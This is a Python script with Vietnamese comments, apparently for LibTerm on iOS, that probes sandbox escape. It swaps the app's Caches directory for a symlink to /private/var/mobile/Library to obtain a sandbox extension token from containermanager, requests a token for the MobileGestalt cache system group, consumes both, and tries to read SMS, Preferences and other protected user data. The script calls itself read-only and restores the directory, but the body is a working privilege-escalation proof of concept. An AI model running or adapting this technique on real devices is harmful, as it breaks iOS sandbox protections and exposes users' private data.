#!/usr/bin/env python3
"""
mg_probe.py — read-only sandbox capability probe for iOS (LibTerm / python3)

Muc tieu:
  1. Kiem tra entitlement cua process hien tai (SecTaskCopyValueForEntitlement)
  2. Symlink trick: lay sandbox token cho /private/var/mobile/Library
  3. SystemGroup query: lay sandbox token cho MG cache container
  4. Do read/write capability bang cach thu open() va bao errno
     - KHONG ghi vao path he thong (chi ghi vao container app de test write-sandbox)
     - KHONG sua file nao trong /private/var/...

Chay: python3 -u mg_probe.py
"""

import ctypes
import ctypes.util
import errno
import os
import sys

# ---------------------------------------------------------------------------
# Cau hinh
# ---------------------------------------------------------------------------

APP_GROUP       = "group.libterm"                  # group cua app dang chay
TARGET_LIBRARY  = "/private/var/mobile/Library"    # path 1 (user mobile)
MG_GROUP_ID     = "systemgroup.com.apple.mobilegestaltcache"
MG_CACHE_HINT   = ("/private/var/containers/Shared/SystemGroup/"
                   "systemgroup.com.apple.mobilegestaltcache/Library/Caches/"
                   "com.apple.MobileGestalt.plist")

# Flag/part cho container_query (tham chieu splork)
Q_PART_DATA         = 0
Q_PART_CACHES       = 3
Q_FLAGS_BASIC       = 0x900000001
Q_FLAGS_SYMLINK     = 0x8100000000

# Container class (theo <container_query.h>)
CLASS_APP_DATA      = 7
CLASS_SYSTEM_GROUP  = 8   # thuong gap; mot so build dung 10

# ---------------------------------------------------------------------------
# Load libs
# ---------------------------------------------------------------------------

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

# --- libc ---
libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

# --- xpc ---
xpc.xpc_array_create.restype            = ctypes.c_void_p
xpc.xpc_array_create.argtypes           = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype           = ctypes.c_void_p
xpc.xpc_string_create.argtypes          = [ctypes.c_char_p]
xpc.xpc_array_append_value.restype      = None
xpc.xpc_array_append_value.argtypes     = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.restype                 = None
xpc.xpc_release.argtypes                = [ctypes.c_void_p]

# --- container manager ---
cm.container_query_create.restype            = ctypes.c_void_p
cm.container_query_create.argtypes           = []
cm.container_query_set_class.restype         = None
cm.container_query_set_class.argtypes        = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.restype  = None
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.restype     = None
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.restype    = None
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.restype                   = None
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.restype                  = None
cm.container_object_free.argtypes                 = [ctypes.c_void_p]

# --- Security.framework (entitlement check) ---
try:
    sec = ctypes.CDLL('/System/Library/Frameworks/Security.framework/Security')
    sec.SecTaskCreateFromSelf.restype          = ctypes.c_void_p
    sec.SecTaskCreateFromSelf.argtypes         = [ctypes.c_void_p]
    sec.SecTaskCopyValueForEntitlement.restype = ctypes.c_void_p
    sec.SecTaskCopyValueForEntitlement.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p]
    # CFRelease / CFStringCreateWithCString
    cf = ctypes.CDLL('/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation')
    cf.CFRelease.restype = None
    cf.CFRelease.argtypes = [ctypes.c_void_p]
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    cf.CFBooleanGetValue.restype = ctypes.c_bool
    cf.CFBooleanGetValue.argtypes = [ctypes.c_void_p]
    cf.CFGetTypeID.restype = ctypes.c_ulong
    cf.CFGetTypeID.argtypes = [ctypes.c_void_p]
    cf.CFBooleanGetTypeID.restype = ctypes.c_ulong
    cf.CFBooleanGetTypeID.argtypes = []
    HAVE_SEC = True
except Exception as e:
    HAVE_SEC = False
    print("[!] Security.framework load failed:", e, flush=True)

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def section(title):
    print("\n" + "=" * 60, flush=True)
    print(title, flush=True)
    print("=" * 60, flush=True)

def has_entitlement(key):
    if not HAVE_SEC:
        return None
    try:
        task = sec.SecTaskCreateFromSelf(None)
        if not task:
            return None
        cfkey = cf.CFStringCreateWithCString(None, key.encode(), 0x08000100)  # kCFStringEncodingUTF8
        val = sec.SecTaskCopyValueForEntitlement(task, cfkey, None)
        cf.CFRelease(cfkey)
        cf.CFRelease(task)
        if not val:
            return False
        is_bool = (cf.CFGetTypeID(val) == cf.CFBooleanGetTypeID())
        res = cf.CFBooleanGetValue(val) if is_bool else True
        cf.CFRelease(val)
        return bool(res)
    except Exception as e:
        print("  [!] has_entitlement(%s) err: %s" % (key, e), flush=True)
        return None

def xpc_array_from_strings(strings):
    arr = xpc.xpc_array_create(None, 0)
    for s in strings:
        sv = xpc.xpc_string_create(s.encode())
        xpc.xpc_array_append_value(arr, sv)
        xpc.xpc_release(sv)
    return arr

def query_container(group_ids, klass, part=None, flags=None):
    """
    Tra ve (path_str_or_None, token_str_or_None).
    Tu quan ly vong doi: object + query + xpc array deu duoc free.
    """
    qq = cm.container_query_create()
    if not qq:
        return None, None, "container_query_create=NULL"

    cm.container_query_set_class(qq, klass)

    arr = xpc_array_from_strings(group_ids)
    cm.container_query_set_group_identifiers(qq, arr)
    xpc.xpc_release(arr)

    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)

    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "get_single_result=NULL"

    p_raw  = cm.container_object_get_path(obj)
    tp_raw = cm.container_copy_sandbox_token(obj)

    path_str  = ctypes.string_at(p_raw).decode()  if p_raw else None
    token_str = None
    if tp_raw:
        try:
            token_str = ctypes.string_at(tp_raw).decode(errors="replace")
        finally:
            libc.free(tp_raw)

    # Giai phong DUNG THU TU: object -> query
    cm.container_object_free(obj)
    cm.container_query_free(qq)

    return path_str, token_str, None

def token_paths(tok):
    if not tok:
        return []
    return [p for p in tok.split(";") if p.startswith("/")]

def is_under(path, root):
    return path == root or path.startswith(root + "/") or path.startswith(root + ";")

# ---------------------------------------------------------------------------
# Probe: open() voi errno ro rang
# ---------------------------------------------------------------------------

def probe_open(path, mode="rb", label=""):
    try:
        fd = os.open(path, os.O_RDONLY if "r" in mode else os.O_WRONLY)
        os.close(fd)
        print("  [OK ]  %-55s %s" % (label or path, mode), flush=True)
        return True
    except OSError as e:
        print("  [ERR]  %-55s %s  errno=%d (%s)" % (
            label or path, mode, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
        return False

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    section("0. Process info")
    print("  python:", sys.version.split()[0], flush=True)
    print("  pid:", os.getpid(), flush=True)
    print("  cwd:", os.getcwd(), flush=True)
    print("  uid/euid:", os.getuid(), os.geteuid(), flush=True)

    section("1. Entitlement check")
    ents = [
        "com.apple.private.security.container-manager",
        "com.apple.private.security.storage.AppDataContainers",
        "com.apple.private.security.storage.SystemGroupContainer",
        "com.apple.private.security.storage.MobileLibrary",
        "com.apple.private.security.storage.MobilePreferences",
        "com.apple.security.application-groups",
    ]
    for e in ents:
        v = has_entitlement(e)
        print("  %-62s -> %s" % (e, v), flush=True)

    section("2. Baseline (khong co sandbox token)")
    print("  listdir TARGET_LIBRARY:", flush=True)
    try:
        print("    OK:", os.listdir(TARGET_LIBRARY)[:5], flush=True)
    except OSError as e:
        print("    ERR errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

    # ---- 2a. container path cua app (class 7, part data) ----
    print("\n  App container (class=%d, part=%d):" % (CLASS_APP_DATA, Q_PART_DATA), flush=True)
    app_cont, _, err = query_container([APP_GROUP], CLASS_APP_DATA,
                                       part=Q_PART_DATA, flags=Q_FLAGS_BASIC)
    if err:
        print("    query err:", err, flush=True)
    else:
        print("    path:", app_cont, flush=True)

    # ---- 2b. SystemGroup container (MG cache) ----
    print("\n  SystemGroup container (class=%d, group=%s):" % (CLASS_SYSTEM_GROUP, MG_GROUP_ID), flush=True)
    sg_path, sg_tok, sg_err = query_container([MG_GROUP_ID], CLASS_SYSTEM_GROUP)
    if sg_err:
        print("    query err:", sg_err, flush=True)
    else:
        print("    path:", sg_path, flush=True)
        print("    token len:", len(sg_tok) if sg_tok else 0, flush=True)
        if sg_tok:
            for p in token_paths(sg_tok):
                print("    token path:", p, flush=True)

    # ---- 2c. Symlink trick cho mobile/Library ----
    section("3. Symlink trick: mobile/Library token")
    if not app_cont:
        print("  skip: khong co app container", flush=True)
    else:
        lib    = app_cont + "/Library"
        caches = lib + "/Caches"
        bak    = caches + ".probe_bak"
        os.makedirs(lib, exist_ok=True)

        if os.path.lexists(bak):
            try: os.unlink(bak)
            except OSError: pass
        if os.path.islink(caches):
            os.unlink(caches)
        if not os.path.exists(caches):
            os.makedirs(caches)

        # Swap
        tok = None
        try:
            os.rename(caches, bak)
            os.symlink(TARGET_LIBRARY, caches)

            p2, tok, err = query_container([APP_GROUP], CLASS_APP_DATA,
                                           part=Q_PART_CACHES, flags=Q_FLAGS_SYMLINK)
            if err:
                print("  query err:", err, flush=True)
            else:
                print("  returned path:", p2, flush=True)
                print("  token len:", len(tok) if tok else 0, flush=True)
                if tok:
                    for tp in token_paths(tok):
                        print("  token path:", tp, "  under Library? ",
                              is_under(tp, TARGET_LIBRARY), flush=True)
        finally:
            # LUON restore
            if os.path.islink(caches):
                os.unlink(caches)
            if os.path.lexists(bak):
                os.rename(bak, caches)

    # ---- 4. Consume token(s) va do read/write ----
    section("4. Consume token & measure read/write")
    handles = []

    def consume(tok, label):
        if not tok:
            print("  skip (no token):", label, flush=True)
            return
        h = libc.sandbox_extension_consume(tok.encode())
        if h < 0:
            e = ctypes.get_errno() if hasattr(ctypes, "get_errno") else None
            print("  [ERR] consume %s -> handle=%d" % (label, h), flush=True)
        else:
            print("  [OK ] consume %s -> handle=%d" % (label, h), flush=True)
            handles.append(h)

    # Consume ca hai neu co
    consume(sg_tok, "SystemGroup(MG)")

    if app_cont:
        # token tu symlink trick nam trong bien `tok` cua scope tren; re-query de co
        # (khong lam lai symlink, chi hoi lai de demo — se None neu khong co)
        pass

    # ---- 4a. Read Library ----
    print("\n  --- Read test: mobile/Library ---", flush=True)
    for name in ["Caches", "Preferences", ".GlobalPreferences.plist",
                 "SMS", "MobileInstallation", "SpringBoard"]:
        probe_open(os.path.join(TARGET_LIBRARY, name), "rb",
                   label="Library/" + name)

    print("\n  --- Read test: MG cache file (trong SystemGroup) ---", flush=True)
    probe_open(MG_CACHE_HINT, "rb", label="MG cache (absolute)")

    if sg_path:
        # duong dan SystemGroup tra ve tu container_query
        mg_guess = os.path.join(sg_path, "Library", "Caches",
                                "com.apple.MobileGestalt.plist")
        probe_open(mg_guess, "rb", label="MG cache (via sg_path)")

    # ---- 4b. Write sandbox test: chi ghi vao container cua app ----
    print("\n  --- Write test (KHONG dong vao he thong) ---", flush=True)
    if app_cont:
        safe_file = os.path.join(app_cont, "Documents", ".probe_write_test")
        os.makedirs(os.path.dirname(safe_file), exist_ok=True)
        try:
            with open(safe_file, "wb") as f:
                f.write(b"x")
            print("  [OK ] write app container: %s" % safe_file, flush=True)
            os.unlink(safe_file)
        except OSError as e:
            print("  [ERR] write app container errno=%d (%s)" % (
                e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

    # Thu ghi vao Library -> ky vong EPERM/EROFS
    print("\n  --- Write test: mobile/Library (ky vong bi chan) ---", flush=True)
    # KHONG ghi that; chi mo O_WRONLY de xem kernel tra gi
    probe_open(os.path.join(TARGET_LIBRARY, "Preferences", ".probe_no_create"),
               "wb", label="Library/Preferences/.probe_no_create")

    # ---- 5. Release ----
    section("5. Release tokens")
    for h in handles:
        r = libc.sandbox_extension_release(h)
        print("  release handle=%d -> %d" % (h, r), flush=True)

    section("DONE")
    print("  Ket luan:", flush=True)
    print("  - Neu 'Read test: mobile/Library' co [OK] => token Library co hieu luc.", flush=True)
    print("  - Neu 'Write test: mobile/Library' [ERR] EPERM/EROFS => chi read, khong write.", flush=True)
    print("  - Neu SystemGroup query NULL => thieu entitlement container-manager.", flush=True)
    print("  - Neu MG cache via sg_path [OK] => doc duoc MG cache (chi doc).", flush=True)

if __name__ == "__main__":
    main()
